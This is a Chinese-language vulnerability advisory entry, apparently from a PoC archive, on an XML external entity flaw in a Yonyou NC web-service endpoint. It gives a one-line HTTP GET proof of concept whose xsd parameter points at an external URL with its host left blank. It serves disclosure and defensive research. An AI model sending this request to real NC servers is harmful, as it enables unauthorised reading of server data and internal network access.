---
title: 用友 NC /uapws/service/nc.itf.bd.crm.IMeasdocExportToCrmService XML 外部实体注入漏洞
cve: ''
severity: 高危
type: XML外部实体注入
vendor: 用友
product: 用友NC
published: '2026-02-06'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/WwSHoVYXrUpZMaolJsw2I8ZhJPwykpHH9hFEFMwl4clX0o1BkAHq0ikNVUE5EdB-TxiQSeL1D1iuYcwDpyfNDM2tYsvKaDhCSl3l2BN37j2wrwQiNwSQmjRrEKPZwtkl4YOPPG0FTvl5VwI5FzkZWU0s9yUo
references:
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20NC%20uapws%20wsdl%20XXE%E6%BC%8F%E6%B4%9E.md
- https://qkl.seebug.org/vuldb/ssvid-93396
- http://wooyun.2xss.cc/bug_detail.php?wybug_id=wooyun-2016-0197897
- https://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2016-0197897
- https://deded.de/archives/1197c280-0a01-449f-9635-a8a30e07fe23
---

# 用友 NC /uapws/service/nc.itf.bd.crm.IMeasdocExportToCrmService XML 外部实体注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WwSHoVYXrUpZMaolJsw2I8ZhJPwykpHH9hFEFMwl4clX0o1BkAHq0ikNVUE5EdB-TxiQSeL1D1iuYcwDpyfNDM2tYsvKaDhCSl3l2BN37j2wrwQiNwSQmjRrEKPZwtkl4YOPPG0FTvl5VwI5FzkZWU0s9yUo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML外部实体注入
- **影响产品**：用友NC
- **收录日期**：2026-02-06
- **PoC 状态**：Public

## 描述

用友 NC 大型企业数字化平台，深度应用新一代数字智能技术，打造开放、互联、融合、智能的一体化平台，聚焦数智化管理、数智化经营、数智化商业等三大企业数智化转型战略方向，提供涵盖数字营销、财务共享、全球司库、智能制造、敏捷供应链、人才管理、智慧协同等18大解决方案，帮助大型企业全面落地数智化。用友 NC 存在 XML 外部实体注入漏洞，该漏洞存在于 /uapws/service/nc.itf.bd.crm.IMeasdocExportToCrmService 接口中，攻击者可以通过上传恶意文件（如包含XXE攻击的XML文件）来利用该漏洞，可能导致服务器敏感信息泄露或进一步的安全风险。

## PoC

```http
GET /uapws/service/nc.itf.bd.crm.IMeasdocExportToCrmService?xsd=http:/// HTTP/1.1
```

独立文件：[`pocs/2026/2026_用友-nc-uapws-service-nc-itf-bd-crm-imeasdocexporttocrmservice-xml-外部实体注入漏洞.http`](../../pocs/2026/2026_用友-nc-uapws-service-nc-itf-bd-crm-imeasdocexporttocrmservice-xml-外部实体注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20NC%20uapws%20wsdl%20XXE%E6%BC%8F%E6%B4%9E.md
- https://qkl.seebug.org/vuldb/ssvid-93396
- http://wooyun.2xss.cc/bug_detail.php?wybug_id=wooyun-2016-0197897
- https://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2016-0197897
- https://deded.de/archives/1197c280-0a01-449f-9635-a8a30e07fe23
